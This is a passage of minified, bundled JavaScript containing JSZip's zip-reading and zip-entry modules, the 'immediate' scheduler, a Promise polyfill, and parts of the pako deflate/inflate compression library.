c,p;for(c=0;c<this.files.length;c++)p=this.files[c],this.reader.setIndex(p.localHeaderOffset),this.checkSignature(n.LOCAL_FILE_HEADER),p.readLocalPart(this.reader),p.handleUTF8(),p.processAttributes()},readCentralDir:function(){var c;for(this.reader.setIndex(this.centralDirOffset);this.reader.readAndCheckSignature(n.CENTRAL_FILE_HEADER);)(c=new l({zip64:this.zip64},this.loadOptions)).readCentralPart(this.reader),this.files.push(c);if(this.centralDirRecords!==this.files.length&&this.centralDirRecords!==0&&this.files.length===0)throw new Error("Corrupted zip or bug: expected "+this.centralDirRecords+" records in central dir, got "+this.files.length)},readEndOfCentral:function(){var c=this.reader.lastIndexOfSignature(n.CENTRAL_DIRECTORY_END);if(c<0)throw this.isSignature(0,n.LOCAL_FILE_HEADER)?new Error("Corrupted zip: can't find end of central directory"):new Error("Can't find end of central directory : is this a zip file ? If it is, see https://stuk.github.io/jszip/documentation/howto/read_zip.html");this.reader.setIndex(c);var p=c;if(this.checkSignature(n.CENTRAL_DIRECTORY_END),this.readBlockEndOfCentral(),this.diskNumber===o.MAX_VALUE_16BITS||this.diskWithCentralDirStart===o.MAX_VALUE_16BITS||this.centralDirRecordsOnThisDisk===o.MAX_VALUE_16BITS||this.centralDirRecords===o.MAX_VALUE_16BITS||this.centralDirSize===o.MAX_VALUE_32BITS||this.centralDirOffset===o.MAX_VALUE_32BITS){if(this.zip64=!0,(c=this.reader.lastIndexOfSignature(n.ZIP64_CENTRAL_DIRECTORY_LOCATOR))<0)throw new Error("Corrupted zip: can't find the ZIP64 end of central directory locator");if(this.reader.setIndex(c),this.checkSignature(n.ZIP64_CENTRAL_DIRECTORY_LOCATOR),this.readBlockZip64EndOfCentralLocator(),!this.isSignature(this.relativeOffsetEndOfZip64CentralDir,n.ZIP64_CENTRAL_DIRECTORY_END)&&(this.relativeOffsetEndOfZip64CentralDir=this.reader.lastIndexOfSignature(n.ZIP64_CENTRAL_DIRECTORY_END),this.relativeOffsetEndOfZip64CentralDir<0))throw new Error("Corrupted zip: can't find the ZIP64 end of central directory");this.reader.setIndex(this.relativeOffsetEndOfZip64CentralDir),this.checkSignature(n.ZIP64_CENTRAL_DIRECTORY_END),this.readBlockZip64EndOfCentral()}var v=this.centralDirOffset+this.centralDirSize;this.zip64&&(v+=20,v+=12+this.zip64EndOfCentralSize);var m=p-v;if(0<m)this.isSignature(p,n.CENTRAL_FILE_HEADER)||(this.reader.zero=m);else if(m<0)throw new Error("Corrupted zip: missing "+Math.abs(m)+" bytes.")},prepareReader:function(c){this.reader=a(c)},load:function(c){this.prepareReader(c),this.readEndOfCentral(),this.readCentralDir(),this.readLocalFiles()}},r.exports=h},{"./reader/readerFor":22,"./signature":23,"./support":30,"./utils":32,"./zipEntry":34}],34:[function(i,r,s){var a=i("./reader/readerFor"),o=i("./utils"),n=i("./compressedObject"),l=i("./crc32"),u=i("./utf8"),h=i("./compressions"),c=i("./support");function p(v,m){this.options=v,this.loadOptions=m}p.prototype={isEncrypted:function(){return(1&this.bitFlag)==1},useUTF8:function(){return(2048&this.bitFlag)==2048},readLocalPart:function(v){var m,f;if(v.skip(22),this.fileNameLength=v.readInt(2),f=v.readInt(2),this.fileName=v.readData(this.fileNameLength),v.skip(f),this.compressedSize===-1||this.uncompressedSize===-1)throw new Error("Bug or corrupted zip : didn't get enough information from the central directory (compressedSize === -1 || uncompressedSize === -1)");if((m=(function(y){for(var b in h)if(Object.prototype.hasOwnProperty.call(h,b)&&h[b].magic===y)return h[b];return null})(this.compressionMethod))===null)throw new Error("Corrupted zip : compression "+o.pretty(this.compressionMethod)+" unknown (inner file : "+o.transformTo("string",this.fileName)+")");this.decompressed=new n(this.compressedSize,this.uncompressedSize,this.crc32,m,v.readData(this.compressedSize))},readCentralPart:function(v){this.versionMadeBy=v.readInt(2),v.skip(2),this.bitFlag=v.readInt(2),this.compressionMethod=v.readString(2),this.date=v.readDate(),this.crc32=v.readInt(4),this.compressedSize=v.readInt(4),this.uncompressedSize=v.readInt(4);var m=v.readInt(2);if(this.extraFieldsLength=v.readInt(2),this.fileCommentLength=v.readInt(2),this.diskNumberStart=v.readInt(2),this.internalFileAttributes=v.readInt(2),this.externalFileAttributes=v.readInt(4),this.localHeaderOffset=v.readInt(4),this.isEncrypted())throw new Error("Encrypted zip are not supported");v.skip(m),this.readExtraFields(v),this.parseZIP64ExtraField(v),this.fileComment=v.readData(this.fileCommentLength)},processAttributes:function(){this.unixPermissions=null,this.dosPermissions=null;var v=this.versionMadeBy>>8;this.dir=!!(16&this.externalFileAttributes),v==0&&(this.dosPermissions=63&this.externalFileAttributes),v==3&&(this.unixPermissions=this.externalFileAttributes>>16&65535),this.dir||this.fileNameStr.slice(-1)!=="/"||(this.dir=!0)},parseZIP64ExtraField:function(){if(this.extraFields[1]){var v=a(this.extraFields[1].value);this.uncompressedSize===o.MAX_VALUE_32BITS&&(this.uncompressedSize=v.readInt(8)),this.compressedSize===o.MAX_VALUE_32BITS&&(this.compressedSize=v.readInt(8)),this.localHeaderOffset===o.MAX_VALUE_32BITS&&(this.localHeaderOffset=v.readInt(8)),this.diskNumberStart===o.MAX_VALUE_32BITS&&(this.diskNumberStart=v.readInt(4))}},readExtraFields:function(v){var m,f,y,b=v.index+this.extraFieldsLength;for(this.extraFields||(this.extraFields={});v.index+4<b;)m=v.readInt(2),f=v.readInt(2),y=v.readData(f),this.extraFields[m]={id:m,length:f,value:y};v.setIndex(b)},handleUTF8:function(){var v=c.uint8array?"uint8array":"array";if(this.useUTF8())this.fileNameStr=u.utf8decode(this.fileName),this.fileCommentStr=u.utf8decode(this.fileComment);else{var m=this.findExtraFieldUnicodePath();if(m!==null)this.fileNameStr=m;else{var f=o.transformTo(v,this.fileName);this.fileNameStr=this.loadOptions.decodeFileName(f)}var y=this.findExtraFieldUnicodeComment();if(y!==null)this.fileCommentStr=y;else{var b=o.transformTo(v,this.fileComment);this.fileCommentStr=this.loadOptions.decodeFileName(b)}}},findExtraFieldUnicodePath:function(){var v=this.extraFields[28789];if(v){var m=a(v.value);return m.readInt(1)!==1||l(this.fileName)!==m.readInt(4)?null:u.utf8decode(m.readData(v.length-5))}return null},findExtraFieldUnicodeComment:function(){var v=this.extraFields[25461];if(v){var m=a(v.value);return m.readInt(1)!==1||l(this.fileComment)!==m.readInt(4)?null:u.utf8decode(m.readData(v.length-5))}return null}},r.exports=p},{"./compressedObject":2,"./compressions":3,"./crc32":4,"./reader/readerFor":22,"./support":30,"./utf8":31,"./utils":32}],35:[function(i,r,s){function a(m,f,y){this.name=m,this.dir=y.dir,this.date=y.date,this.comment=y.comment,this.unixPermissions=y.unixPermissions,this.dosPermissions=y.dosPermissions,this._data=f,this._dataBinary=y.binary,this.options={compression:y.compression,compressionOptions:y.compressionOptions}}var o=i("./stream/StreamHelper"),n=i("./stream/DataWorker"),l=i("./utf8"),u=i("./compressedObject"),h=i("./stream/GenericWorker");a.prototype={internalStream:function(m){var f=null,y="string";try{if(!m)throw new Error("No output type specified.");var b=(y=m.toLowerCase())==="string"||y==="text";y!=="binarystring"&&y!=="text"||(y="string"),f=this._decompressWorker();var k=!this._dataBinary;k&&!b&&(f=f.pipe(new l.Utf8EncodeWorker)),!k&&b&&(f=f.pipe(new l.Utf8DecodeWorker))}catch(x){(f=new h("error")).error(x)}return new o(f,y,"")},async:function(m,f){return this.internalStream(m).accumulate(f)},nodeStream:function(m,f){return this.internalStream(m||"nodebuffer").toNodejsStream(f)},_compressWorker:function(m,f){if(this._data instanceof u&&this._data.compression.magic===m.magic)return this._data.getCompressedWorker();var y=this._decompressWorker();return this._dataBinary||(y=y.pipe(new l.Utf8EncodeWorker)),u.createWorkerFrom(y,m,f)},_decompressWorker:function(){return this._data instanceof u?this._data.getContentWorker():this._data instanceof h?this._data:new n(this._data)}};for(var c=["asText","asBinary","asNodeBuffer","asUint8Array","asArrayBuffer"],p=function(){throw new Error("This method has been removed in JSZip 3.0, please check the upgrade guide.")},v=0;v<c.length;v++)a.prototype[c[v]]=p;r.exports=a},{"./compressedObject":2,"./stream/DataWorker":27,"./stream/GenericWorker":28,"./stream/StreamHelper":29,"./utf8":31}],36:[function(i,r,s){(function(a){var o,n,l=a.MutationObserver||a.WebKitMutationObserver;if(l){var u=0,h=new l(m),c=a.document.createTextNode("");h.observe(c,{characterData:!0}),o=function(){c.data=u=++u%2}}else if(a.setImmediate||a.MessageChannel===void 0)o="document"in a&&"onreadystatechange"in a.document.createElement("script")?function(){var f=a.document.createElement("script");f.onreadystatechange=function(){m(),f.onreadystatechange=null,f.parentNode.removeChild(f),f=null},a.document.documentElement.appendChild(f)}:function(){setTimeout(m,0)};else{var p=new a.MessageChannel;p.port1.onmessage=m,o=function(){p.port2.postMessage(0)}}var v=[];function m(){var f,y;n=!0;for(var b=v.length;b;){for(y=v,v=[],f=-1;++f<b;)y[f]();b=v.length}n=!1}r.exports=function(f){v.push(f)!==1||n||o()}}).call(this,typeof Zt<"u"?Zt:typeof self<"u"?self:typeof window<"u"?window:{})},{}],37:[function(i,r,s){var a=i("immediate");function o(){}var n={},l=["REJECTED"],u=["FULFILLED"],h=["PENDING"];function c(b){if(typeof b!="function")throw new TypeError("resolver must be a function");this.state=h,this.queue=[],this.outcome=void 0,b!==o&&f(this,b)}function p(b,k,x){this.promise=b,typeof k=="function"&&(this.onFulfilled=k,this.callFulfilled=this.otherCallFulfilled),typeof x=="function"&&(this.onRejected=x,this.callRejected=this.otherCallRejected)}function v(b,k,x){a(function(){var z;try{z=k(x)}catch(C){return n.reject(b,C)}z===b?n.reject(b,new TypeError("Cannot resolve promise with itself")):n.resolve(b,z)})}function m(b){var k=b&&b.then;if(b&&(typeof b=="object"||typeof b=="function")&&typeof k=="function")return function(){k.apply(b,arguments)}}function f(b,k){var x=!1;function z(O){x||(x=!0,n.reject(b,O))}function C(O){x||(x=!0,n.resolve(b,O))}var R=y(function(){k(C,z)});R.status==="error"&&z(R.value)}function y(b,k){var x={};try{x.value=b(k),x.status="success"}catch(z){x.status="error",x.value=z}return x}(r.exports=c).prototype.finally=function(b){if(typeof b!="function")return this;var k=this.constructor;return this.then(function(x){return k.resolve(b()).then(function(){return x})},function(x){return k.resolve(b()).then(function(){throw x})})},c.prototype.catch=function(b){return this.then(null,b)},c.prototype.then=function(b,k){if(typeof b!="function"&&this.state===u||typeof k!="function"&&this.state===l)return this;var x=new this.constructor(o);return this.state!==h?v(x,this.state===u?b:k,this.outcome):this.queue.push(new p(x,b,k)),x},p.prototype.callFulfilled=function(b){n.resolve(this.promise,b)},p.prototype.otherCallFulfilled=function(b){v(this.promise,this.onFulfilled,b)},p.prototype.callRejected=function(b){n.reject(this.promise,b)},p.prototype.otherCallRejected=function(b){v(this.promise,this.onRejected,b)},n.resolve=function(b,k){var x=y(m,k);if(x.status==="error")return n.reject(b,x.value);var z=x.value;if(z)f(b,z);else{b.state=u,b.outcome=k;for(var C=-1,R=b.queue.length;++C<R;)b.queue[C].callFulfilled(k)}return b},n.reject=function(b,k){b.state=l,b.outcome=k;for(var x=-1,z=b.queue.length;++x<z;)b.queue[x].callRejected(k);return b},c.resolve=function(b){return b instanceof this?b:n.resolve(new this(o),b)},c.reject=function(b){var k=new this(o);return n.reject(k,b)},c.all=function(b){var k=this;if(Object.prototype.toString.call(b)!=="[object Array]")return this.reject(new TypeError("must be an array"));var x=b.length,z=!1;if(!x)return this.resolve([]);for(var C=new Array(x),R=0,O=-1,j=new this(o);++O<x;)P(b[O],O);return j;function P(H,K){k.resolve(H).then(function(E){C[K]=E,++R!==x||z||(z=!0,n.resolve(j,C))},function(E){z||(z=!0,n.reject(j,E))})}},c.race=function(b){var k=this;if(Object.prototype.toString.call(b)!=="[object Array]")return this.reject(new TypeError("must be an array"));var x=b.length,z=!1;if(!x)return this.resolve([]);for(var C=-1,R=new this(o);++C<x;)O=b[C],k.resolve(O).then(function(j){z||(z=!0,n.resolve(R,j))},function(j){z||(z=!0,n.reject(R,j))});var O;return R}},{immediate:36}],38:[function(i,r,s){var a={};(0,i("./lib/utils/common").assign)(a,i("./lib/deflate"),i("./lib/inflate"),i("./lib/zlib/constants")),r.exports=a},{"./lib/deflate":39,"./lib/inflate":40,"./lib/utils/common":41,"./lib/zlib/constants":44}],39:[function(i,r,s){var a=i("./zlib/deflate"),o=i("./utils/common"),n=i("./utils/strings"),l=i("./zlib/messages"),u=i("./zlib/zstream"),h=Object.prototype.toString,c=0,p=-1,v=0,m=8;function f(b){if(!(this instanceof f))return new f(b);this.options=o.assign({level:p,method:m,chunkSize:16384,windowBits:15,memLevel:8,strategy:v,to:""},b||{});var k=this.options;k.raw&&0<k.windowBits?k.windowBits=-k.windowBits:k.gzip&&0<k.windowBits&&k.windowBits<16&&(k.windowBits+=16),this.err=0,this.msg="",this.ended=!1,this.chunks=[],this.strm=new u,this.strm.avail_out=0;var x=a.deflateInit2(this.strm,k.level,k.method,k.windowBits,k.memLevel,k.strategy);if(x!==c)throw new Error(l[x]);if(k.header&&a.deflateSetHeader(this.strm,k.header),k.dictionary){var z;if(z=typeof k.dictionary=="string"?n.string2buf(k.dictionary):h.call(k.dictionary)==="[object ArrayBuffer]"?new Uint8Array(k.dictionary):k.dictionary,(x=a.deflateSetDictionary(this.strm,z))!==c)throw new Error(l[x]);this._dict_set=!0}}function y(b,k){var x=new f(k);if(x.push(b,!0),x.err)throw x.msg||l[x.err];return x.result}f.prototype.push=function(b,k){var x,z,C=this.strm,R=this.options.chunkSize;if(this.ended)return!1;z=k===~~k?k:k===!0?4:0,typeof b=="string"?C.input=n.string2buf(b):h.call(b)==="[object ArrayBuffer]"?C.input=new Uint8Array(b):C.input=b,C.next_in=0,C.avail_in=C.input.length;do{if(C.avail_out===0&&(C.output=new o.Buf8(R),C.next_out=0,C.avail_out=R),(x=a.deflate(C,z))!==1&&x!==c)return this.onEnd(x),!(this.ended=!0);C.avail_out!==0&&(C.avail_in!==0||z!==4&&z!==2)||(this.options.to==="string"?this.onData(n.buf2binstring(o.shrinkBuf(C.output,C.next_out))):this.onData(o.shrinkBuf(C.output,C.next_out)))}while((0<C.avail_in||C.avail_out===0)&&x!==1);return z===4?(x=a.deflateEnd(this.strm),this.onEnd(x),this.ended=!0,x===c):z!==2||(this.onEnd(c),!(C.avail_out=0))},f.prototype.onData=function(b){this.chunks.push(b)},f.prototype.onEnd=function(b){b===c&&(this.options.to==="string"?this.result=this.chunks.join(""):this.result=o.flattenChunks(this.chunks)),this.chunks=[],this.err=b,this.msg=this.strm.msg},s.Deflate=f,s.deflate=y,s.deflateRaw=function(b,k){return(k=k||{}).raw=!0,y(b,k)},s.gzip=function(b,k){return(k=k||{}).gzip=!0,y(b,k)}},{"./utils/common":41,"./utils/strings":42,"./zlib/deflate":46,"./zlib/messages":51,"./zlib/zstream":53}],40:[function(i,r,s){var a=i("./zlib/inflate"),o=i("./utils/common"),n=i("./utils/strings"),l=i("./zlib/constants"),u=i("./zlib/messages"),h=i("./zlib/zstream"),c=i("./zlib/gzheader"),p=Object.prototype.toString;function v(f){if(!(this instanceof v))return new v(f);this.options=o.assign({chunkSize:16384,windowBits:0,to:""},f||{});var y=this.options;y.raw&&0<=y.windowBits&&y.windowBits<16&&(y.windowBits=-y.windowBits,y.windowBits===0&&(y.windowBits=-15)),!(0<=y.windowBits&&y.windowBits<16)||f&&f.windowBits||(y.windowBits+=32),15<y.windowBits&&y.windowBits<48&&(15&y.windowBits)==0&&(y.windowBits|=15),this.err=0,this.msg="",this.ended=!1,this.chunks=[],this.strm=new h,this.strm.avail_out=0;var b=a.inflateInit2(this.strm,y.windowBits);if(b!==l.Z_OK)throw new Error(u[b]);this.header=new c,a.inflateGetHeader(this.strm,this.header)}function m(f,y){var b=new v(y);if(b.push(f,!0),b.err)throw b.msg||u[b.err];return b.result}v.prototype.push=function(f,y){var b,k,x,z,C,R,O=this.strm,j=this.options.chunkSize,P=this.options.dictionary,H=!1;if(this.ended)return!1;k=y===~~y?y:y===!0?l.Z_FINISH:l.Z_NO_FLUSH,typeof f=="string"?O.input=n.binstring2buf(f):p.call(f)==="[object ArrayBuffer]"?O.input=new Uint8Array(f):O.input=f,O.next_in=0,O.avail_in=O.input.length;do{if(O.avail_out===0&&(O.output=new o.Buf8(j),O.next_out=0,O.avail_out=j),(b=a.inflate(O,l.Z_NO_FLUSH))===l.Z_NEED_DICT&&P&&(R=typeof P=="string"?n.string2buf(P):p.call(P)==="[object ArrayBuffer]"?new Uint8Array(P):P,b=a.inflateSetDictionary(this.strm,R)),b===l.Z_BUF_ERROR&&H===!0&&(b=l.Z_OK,H=!1),b!==l.Z_STREAM_END&&b!==l.Z_OK)return this.onEnd(b),!(this.ended=!0);O.next_out&&(O.avail_out!==0&&b!==l.Z_STREAM_END&&(O.avail_in!==0||k!==l.Z_FINISH&&k!==l.Z_SYNC_FLUSH)||(this.options.to==="string"?(x=n.utf8border(O.output,O.next_out),z=O.next_out-x,C=n.buf2string(O.output,x),O.next_out=z,O.avail_out=j-z,z&&o.arraySet(O.output,O.output,x,z,0),this.onData(C)):this.onData(o.shrinkBuf(O.output,O.next_out)))),O.avail_in===0&&O.avail_out===0&&(H=!0)}while((0<O.avail_in||O.avail_out===0)&&b!==l.Z_STREAM_END);return b===l.Z_STREAM_END&&(k=l.Z_FINISH),k===l.Z_FINISH?(b=a.inflateEnd(this.strm),this.onEnd(b),this.ended=!0,b===l.Z_OK):k!==l.Z_SYNC_FLUSH||(this.onEnd(l.Z_OK),!(O.avail_out=0))},v.prototype.onData=function(f){this.chunks.push(f)},v.prototype.onEnd=function(f){f===l.Z_OK&&(this.options.to==="string"?this.result=this.chunks.join(""):this.result=o.flattenChunks(this.chunks)),this.chunks=[],this.err=f,this.msg=this.strm.msg},s.Inflate=v,s.inflate=m,s.inflateRaw=function(f,y){return(y=y||{}).raw=!0,m(f,y)},s.ungzip=m},{"./utils/common":41,"./utils/strings":42,"./zlib/constants":44,"./zlib/gzheader":47,"./zlib/inflate":49,"./zlib/messages":51,"./zlib/zstream":53}],41:[function(i,r,s){var a=typeof Uint8Array<"u"&&typeof Uint16Array<"u"&&typeof Int32Array<"u";s.assign=function(l){for(var u=Array.prototype.slice.call(arguments,1);u.length;){var h=u.shift();if(h){if(typeof h!="object")throw new TypeError(h+"must be non-object");for(var c in h)h.hasOwnProperty(c)&&(l[c]=h[c])}}return l},s.shrinkBuf=function(l,u){return l.length===u?l:l.subarray?l.subarray(0,u):(l.length=u,l)};var o={arraySet:function(l,u,h,c,p){if(u.subarray&&l.subarray)l.set(u.subarray(h,h+c),p);else for(var v=0;v<c;v++)l[p+v]=u[h+v]},flattenChunks:function(l){var u,h,c,p,v,m;for(u=c=0,h=l.length;u<h;u++)c+=l[u].length;for(m=new Uint8Array(c),u=p=0,h=l.length;u<h;u++)v=l[u],m.set(v,p),p+=v.length;return m}},n={arraySet:function(l,u,h,c,p){for(var v=0;v<c;v++)l[p+v]=u[h+v]},flattenChunks:function(l){return[].concat.apply([],l)}};s.setTyped=function(l){l?(s.Buf8=Uint8Array,s.Buf16=Uint16Array,s.Buf32=Int32Array,s.assign(s,o)):(s.Buf8=Array,s.Buf16=Array,s.Buf32=Array,s.assign(s,n))},s.setTyped(a)},{}],42:[function(i,r,s){var a=i("./common"),o=!0,n=!0;try{String.fromCharCode.apply(null,[0])}catch{o=!1}try{String.fromCharCode.apply(null,new Uint8Array(1))}catch{n=!1}for(var l=new a.Buf8(256),u=0;u<256;u++)l[u]=252<=u?6:248<=u?5:240<=u?4:224<=u?3:192<=u?2:1;function h(c,p){if(p<65537&&(c.subarray&&n||!c.subarray&&o))return String.fromCharCode.apply(null,a.shrinkBuf(c,p));for(var v="",m=0;m<p;m++)v+=String.fromCharCode(c[m]);return v}l[254]=l[254]=1,s.string2buf=function(c){var p,v,m,f,y,b=c.length,k=0;for(f=0;f<b;f++)(64512&(v=c.charCodeAt(f)))==55296&&f+1<b&&(64512&(m=c.charCodeAt(f+1)))==56320&&(v=65536+(v-55296<<10)+(m-56320),f++),k+=v<128?1:v<2048?2:v<65536?3:4;for(p=new a.Buf8(k),f=y=0;y<k;f++)(64512&(v=c.charCodeAt(f)))==55296&&f+1<b&&(64512&(m=c.charCodeAt(f+1)))==56320&&(v=65536+(v-55296<<10)+(m-56320),f++),v<128?p[y++]=v:(v<2048?p[y++]=192|v>>>6:(v<65536?p[y++]=224|v>>>12:(p[y++]=240|v>>>18,p[y++]=128|v>>>12&63),p[y++]=128|v>>>6&63),p[y++]=128|63&v);return p},s.buf2binstring=function(c){return h(c,c.length)},s.binstring2buf=function(c){for(var p=new a.Buf8(c.length),v=0,m=p.length;v<m;v++)p[v]=c.charCodeAt(v);return p},s.buf2string=function(c,p){var v,m,f,y,b=p||c.length,k=new Array(2*b);for(v=m=0;v<b;)if((f=c[v++])<128)k[m++]=f;else if(4<(y=l[f]))k[m++]=65533,v+=y-1;else{for(f&=y===2?31:y===3?15:7;1<y&&v<b;)f=f<<6|63&c[v++],y--;1<y?k[m++]=65533:f<65536?k[m++]=f:(f-=65536,k[m++]=55296|f>>10&1023,k[m++]=56320|1023&f)}return h(k,m)},s.utf8border=function(c,p){var v;for((p=p||c.length)>c.length&&(p=c.length),v=p-1;0<=v&&(192&c[v])==128;)v--;return v<0||v===0?p:v+l[c[v]]>p?v:p}},{"./common":41}],43:[function(i,r,s){r.exports=function(a,o,n,l){for(var u=65535&a|0,h=a>>>16&65535|0,c=0;n!==0;){for(n-=c=2e3<n?2e3:n;h=h+(u=u+o[l++]|0)|0,--c;);u%=65521,h%=65521}return u|h<<16|0}},{}],44:[function(i,r,s){r.exports={Z_NO_FLUSH:0,Z_PARTIAL_FLUSH:1,Z_SYNC_FLUSH:2,Z_FULL_FLUSH:3,Z_FINISH:4,Z_BLOCK:5,Z_TREES:6,Z_OK:0,Z_STREAM_END:1,Z_NEED_DICT:2,Z_ERRNO:-1,Z_STREAM_ERROR:-2,Z_DATA_ERROR:-3,Z_BUF_ERROR:-5,Z_NO_COMPRESSION:0,Z_BEST_SPEED:1,Z_BEST_COMPRESSION:9,Z_DEFAULT_COMPRESSION:-1,Z_FILTERED:1,Z_HUFFMAN_ONLY:2,Z_RLE:3,Z_FIXED:4,Z_DEFAULT_STRATEGY:0,Z_BINARY:0,Z_TEXT:1,Z_UNKNOWN:2,Z_DEFLATED:8}},{}],45:[function(i,r,s){var a=(function(){for(var o,n=[],l=0;l<256;l++){o=l;for(var u=0;u<8;u++)o=1&o?3988292384^o>>>1:o>>>1;n[l]=o}return n})();r.exports=function(o,n,l,u){var h=a,c=u+l;o^=-1;for(var p=u;p<c;p++)o=o>>>8^h[255&(o^n[p])];return-1^o}},{}],46:[function(i,r,s){var a,o=i("../utils/common"),n=i("./trees"),l=i("./adler32"),u=i("./crc32"),h=i("./messages"),c=0,p=4,v=0,m=-2,f=-1,y=4,b=2,k=8,x=9,z=286,C=30,R=19,O=2*z+1,j=15,P=3,H=258,K=H+P+1,E=42,$=113,d=1,B=2,J=3,N=4;function U(g,D){return g.msg=h[D],D}function q(g){return(g<<1)-(4<g?9:0)}function ie(g){for(var D=g.length;0<=--D;)g[D]=0}function A(g){var D=g.state,F=D.pending;F>g.avail_out&&(F=g.avail_out),F!==0&&(o.arraySet(g.output,D.pending_buf,D.pending_out,F,g.next_out),g.next_out+=F,D.pending_out+=F,g.total_out+=F,g.avail_out-=F,D.pending-=F,D.pending===0&&(D.pending_out=0))}function L(g,D){n._tr_flush_block(g,0<=g.block_start?g.block_start:-1,g.strstart-g.block_start,D),g.block_start=g.strstart,A(g.strm)}function te(g,D){g.pending_buf[g.pending++]=D}function Y(g,D){g.pending_buf[g.pending++]=D>>>8&255,g.pending_buf[g.pending++]=255&D}function X(g,D){var F,S,_=g.max_chain_length,T=g.strstart,W=g.prev_length,Z=g.nice_match,M=g.strstart>g.w_size-K?g.strstart-(g.w_size-K):0,V=g.window,ee=g.w_mask,G=g.prev,ae=g.strstart+H,he=V[T+W-1],ue=V[T+W];g.prev_length>=g.good_match&&(_>>=2),Z>g.lookahead&&(Z=g.lookahead);do if(V[(F=D)+W]===ue&&V[F+W-1]===he&&V[F]===V[T]&&V[++F]===V[T+1]){T+=2,F++;do;while(V[++T]===V[++F]&&V[++T]===V[++F]&&V[++T]===V[++F]&&V[++T]===V[++F]&&V[++T]===V[++F]&&V[++T]===V[++F]&&V[++T]===V[++F]&&V[++T]===V[++F]&&T<ae);if(S=H-(ae-T),T=ae-H,W<S){if(g.match_start=D,Z<=(W=S))break;he=V[T+W-1],ue=V[T+W]}}while((D=G[D&ee])>M&&--_!=0);return W<=g.lookahead?W:g.lookahead}function ve(g){var D,F,S,_,T,W,Z,M,V,ee,G=g.w_size;do{if(_=g.window_size-g.lookahead-g.strstart,g.strstart>=G+(G-K)){for(o.arraySet(g.window,g.window,G,G,0),g.match_start-=G,g.strstart-=G,g.block_start-=G,D=F=g.hash_size;S=g.head[--D],g.head[D]=G<=S?S-G:0,--F;);for(D=F=G;S=g.prev[--D],g.prev[D]=G<=S?S-G:0,--F;);_+=G}if(g.strm.avail_in===0)break;if(W=g.strm,Z=g.window,M=g.strstart+g.lookahead,V=_,ee=void 0,ee=W.avail_in,V<ee&&(ee=V),F=ee===0?0:(W.avail_in-=ee,o.arraySet(Z,W.input,W.next_in,ee,M),W.state.wrap===1?W.adler=l(W.adler,Z,ee,M):W.state.wrap===2&&(W.adler=u(W.adler,Z,ee,M)),W.next_in+=ee,W.total_in+=ee,ee),g.lookahead+=F,g.lookahead+g.insert>=P)for(T=g.strstart-g.insert,g.ins_h=g.window[T],g.ins_h=(g.ins_h<<g.hash_shift^g.window[T+1])&g.hash_mask;g.insert&&(g.ins_h=(g.ins_h<<g.hash_shift^g.window[T+P-1])&g.hash_mask,g.prev[T&g.w_mask]=g.head[g.ins_h],g.head[g.ins_h]=T,T++,g.insert--,!(g.lookahead+g.insert<P)););}while(g.lookahead<K&&g.strm.avail_in!==0)}function se(g,D){for(var F,S;;){if(g.lookahead<K){if(ve(g),g.lookahead<K&&D===c)return d;if(g.lookahead===0)break}if(F=0,g.lookahead>=P&&(g.ins_h=(g.ins_h<<g.hash_shift^g.window[g.strstart+P-1])&g.hash_mask,F=g.prev[g.strstart&g.w_mask]=g.head[g.ins_h],g.head[g.ins_h]=g.strstart),F!==0&&g.strstart-F<=g.w_size-K&&(g.match_length=X(g,F)),g.match_length>=P)if(S=n._tr_tally(g,g.strstart-g.match_start,g.match_length-P),g.lookahead-=g.match_length,g.match_length<=g.max_lazy_match&&g.lookahead>=P){for(g.match_length--;g.strstart++,g.ins_h=(g.ins_h<<g.hash_shift^g.window[g.strstart+P-1])&g.hash_mask,F=g.prev[g.strstart&g.w_mask]=g.head[g.ins_h],g.head[g.ins_h]=g.strstart,--g.match_length!=0;);g.strstart++}else g.strstart+=g.match_length,g.match_length=0,g.ins_h=g.window[g.strstart],g.ins_h=(g.ins_h<<g.hash_shift^g.window[g.strstart+1])&g.hash_mask;else S=n._tr_tally(g,0,g.window[g.strstart]),g.lookahead--,g.strstart++;if(S&&(L(g,!1),g.strm.avail_out===0))return d}return g.insert=g.strstart<P-1?g.strstart:P-1,D===p?(L(g,!0),g.strm.avail_out===0?J:N):g.last_lit&&(L(g,!1),g.strm.avail_out===0)?d:B}function le(g,D){for(var F,S,_;;){if(g.lookahead<K){if(ve(g),g.lookahead<K&&D===c)return d;if(g.lookahead===0)break}if(F=0,g.lookahead>=P&&(g.ins_h=(g.ins_h<<g.hash_shift^g.window[g.strstart+P-1])&g.hash_mask,F=g.prev[g.strstart&g.w_mask]=g.head[g.ins_h],g.head[g.ins_h]=g.strstart),g.prev_length=g.match_length,g.prev_match=g.match_start,g.match_length=P-1,F!==0&&g.prev_length<g.max_lazy_match&&g.strstart-F<=g.w_size-K&&(g.match_length=X(g,F),g.match_length<=5&&(g.strategy===1||g.match_length===P&&4096<g.strstart-g.match_start)&&(g.match_length=P-1)),g.prev_length>=P&&g.match_length<=g.prev_length){for(_=g.strstart+g.lookahead-P,S=n._tr_tally(g,g.strstart-1-g.prev_match,g.prev_length-P),g.lookahead-=g.prev_length-1,g.prev_length-=2;++g.strstart<=_&&(g.ins_h=(g.ins_h<<g.hash_shift^g.window[g.strstart+P-1])&g.hash_mask,F=g.prev[g.strstart&g.w_mask]=g.head[g.ins_h],g.head[g.ins_h]=g.strstart),--g.prev_length!=0;);if(g.match_available=0,g.match_length=P-1,g.strstart++,S&&(L(g,!1),g.strm.avail_out===0))return d}else if(g.match_available){if((S=n._tr_tally(g,0,g.window[g.strstart-1]))&&L(g,!1),g.strstart++,g.lookahead--,g.strm.avail_out===0)return d}else g.match_available=1,g.strstart++,g.lookahead--}return g.match_available&&(S=n._tr_tally(g,0,g.window[g.strstart-1]),g.match_available=0),g.insert=g.strstart<P-1?g.strstart:P-1,D===p?(L(g,!0),g.strm.avail_out===0?J:N):g.last_lit&&(L(g,!1),g.strm.avail_out===0)?d:B}function oe(g,D,F,S,_){this.good_length=g,this.max_lazy=D,this.nice_length=F,this.max_chain=S,this.func=_}function re(){this.strm=null,this.status=0,this.pending_buf=null,this.pending_buf_size=0,this.pending_out=0,this.pending=0,this.wrap=0,this.gzhead=null,this.gzindex=0,this.method=k,this.last_flush=-1,this.w_size=0,this.w_bits=0,this.w_mask=0,this.window=null,this.window_size=0,this.prev=null,this.head=null,this.ins_h=0,this.hash_size=0,this.hash_bits=0,this.hash_mask=0,this.hash_shift=0,this.block_start=0,this.match_length=0,this.prev_match=0,this.match_available=0,this.strstart=0,this.match_start=0,this.lookahead=0,this.prev_length=0,this.max_chain_length=0,this.max_lazy_match=0,this.level=0,this.strategy=0,this.good_match=0,this.nice_match=0,this.dyn_ltree=new 